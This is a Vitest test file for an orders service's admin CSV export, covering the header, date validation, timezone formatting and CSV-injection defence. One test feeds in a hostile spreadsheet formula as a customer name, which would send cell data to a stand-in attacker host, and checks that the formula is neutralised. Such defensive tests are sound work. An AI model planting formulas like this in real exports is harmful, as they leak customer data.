import type { FastifyInstance } from 'fastify';
import { describe, expect, it, vi } from 'vitest';
import { OrdersService } from './orders.service';

describe('OrdersService admin export csv', () => {
  it('returns CSV with header and order rows', async () => {
    const fastify = {
      prisma: {
        order: {
          findMany: vi.fn().mockResolvedValue([
            {
              orderNumber: 'ORD-2026-00001',
              status: 'CONFIRMED',
              total: 12500,
              createdAt: new Date('2026-04-27T00:00:00.000Z'),
              user: {
                firstName: 'Asha',
                lastName: 'Reddy',
                email: 'asha@example.com',
                phone: '9999999999'
              },
              payment: {
                method: 'upi',
                status: 'CAPTURED'
              }
            }
          ])
        }
      }
    } as unknown as FastifyInstance;

    const service = new OrdersService(fastify);
    const csv = await service.adminExportOrdersCsv({
      from: '2026-04-01T00:00:00.000Z',
      to: '2026-04-30T23:59:59.999Z'
    });

    expect(csv).toContain('orderNumber,createdAt,status,totalPaise,customerName,customerEmail,customerPhone,paymentMethod,paymentStatus');
    expect(csv).toContain('"ORD-2026-00001"');
    expect(csv).toContain('"asha@example.com"');
    expect(csv).toContain('"CAPTURED"');
  });

  it('neutralises spreadsheet formulas in customer-controlled fields (CSV injection)', async () => {
    const fastify = {
      prisma: {
        order: {
          findMany: vi.fn().mockResolvedValue([
            {
              orderNumber: 'ORD-2026-00002',
              status: 'CONFIRMED',
              total: 100,
              createdAt: new Date('2026-04-27T00:00:00.000Z'),
              user: {
                firstName: '=HYPERLINK("https://evil.example/?d="&B2,"Click")',
                lastName: '',
                email: '@evil.example',
                phone: null
              },
              payment: null
            }
          ])
        }
      }
    } as unknown as FastifyInstance;

    const service = new OrdersService(fastify);
    const csv = await service.adminExportOrdersCsv({
      from: '2026-04-01T00:00:00.000Z',
      to: '2026-04-30T23:59:59.999Z'
    });

    expect(csv).toContain(`"'=HYPERLINK(""https://evil.example/?d=""&B2,""Click"")"`);
    expect(csv).toContain(`"'@evil.example"`);
    expect(csv).toContain('"100"');
  });

  it('throws validation error when from is after to', async () => {
    const fastify = {
      prisma: {
        order: {
          findMany: vi.fn()
        }
      }
    } as unknown as FastifyInstance;

    const service = new OrdersService(fastify);

    await expect(
      service.adminExportOrdersCsv({
        from: '2026-05-01T00:00:00.000Z',
        to: '2026-04-01T00:00:00.000Z'
      })
    ).rejects.toMatchObject({
      code: 'VALIDATION_ERROR'
    });
  });

  it('prints the order time in Indian time, so it falls on the day the store sold it', async () => {
    const findMany = vi.fn().mockResolvedValue([
      {
        orderNumber: 'ORD-1',
        status: 'CONFIRMED',
        total: 100,
        createdAt: new Date('2026-03-31T19:15:00.000Z'),
        user: { firstName: 'Asha', lastName: '', email: null, phone: null },
        payment: null
      }
    ]);
    const service = new OrdersService({ prisma: { order: { findMany } } } as unknown as FastifyInstance);

    const csv = await service.adminExportOrdersCsv({
      from: '2026-03-31T18:30:00.000Z',
      to: '2026-04-30T18:29:59.999Z'
    });

    expect(csv).toContain('"ORD-1","2026-04-01 00:45"');
  });
});
